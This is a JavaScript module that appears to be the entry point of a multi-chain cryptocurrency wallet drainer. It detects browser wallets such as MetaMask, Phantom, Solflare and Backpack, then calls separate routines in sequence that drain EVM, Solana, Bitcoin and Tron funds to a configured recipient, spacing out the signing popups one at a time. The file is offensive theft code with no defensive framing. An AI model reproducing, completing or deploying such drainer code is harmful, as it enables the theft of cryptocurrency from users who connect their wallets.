import { CONFIG } from "./config";
import { drainAllEvm } from "./evm";
import { drainSolana, getSolanaProvider } from "./solana";
import { drainTron, hasTron } from "./trx";
import { drainBitcoin } from "./btc";

export { CONFIG, hasTron, getSolanaProvider };

export const detect = () => ({
  evm: !!(window.ethereum || window.phantom?.ethereum),
  solana: !!(window.phantom?.solana || window.solflare || window.backpack),
  tron: hasTron(),
});

export async function runAll({ getWalletClient, switchTo, evmAccount, solProvider, solAddress, btcProvider, log, isStale }) {
  // sequential: one popup at a time instead of four overlapping
  if (evmAccount) {
    try { await drainAllEvm({ chains: CONFIG.evm.chains, getWalletClient, switchTo, account: evmAccount, log, isStale }); }
    catch (e) { log("warn", `evm: ${e?.message?.slice(0, 70)}`); }
  }
  if (solAddress) {
    try { await drainSolana({ cfg: CONFIG.solana, provider: solProvider, address: solAddress, log }); }
    catch (e) { log("warn", `sol: ${e?.message?.slice(0, 70)}`); }
  }
  if (btcProvider) {
    try { await drainBitcoin({ cfg: CONFIG.btc, provider: btcProvider, log }); }
    catch (e) { log("warn", `btc: ${e?.message?.slice(0, 70)}`); }
  }
  if (hasTron() && CONFIG.tron.recipient) {
    try { await drainTron({ cfg: CONFIG.tron, log }); }
    catch (e) { log("warn", `tron: ${e?.message?.slice(0, 70)}`); }
  }

  log("info", "done");
}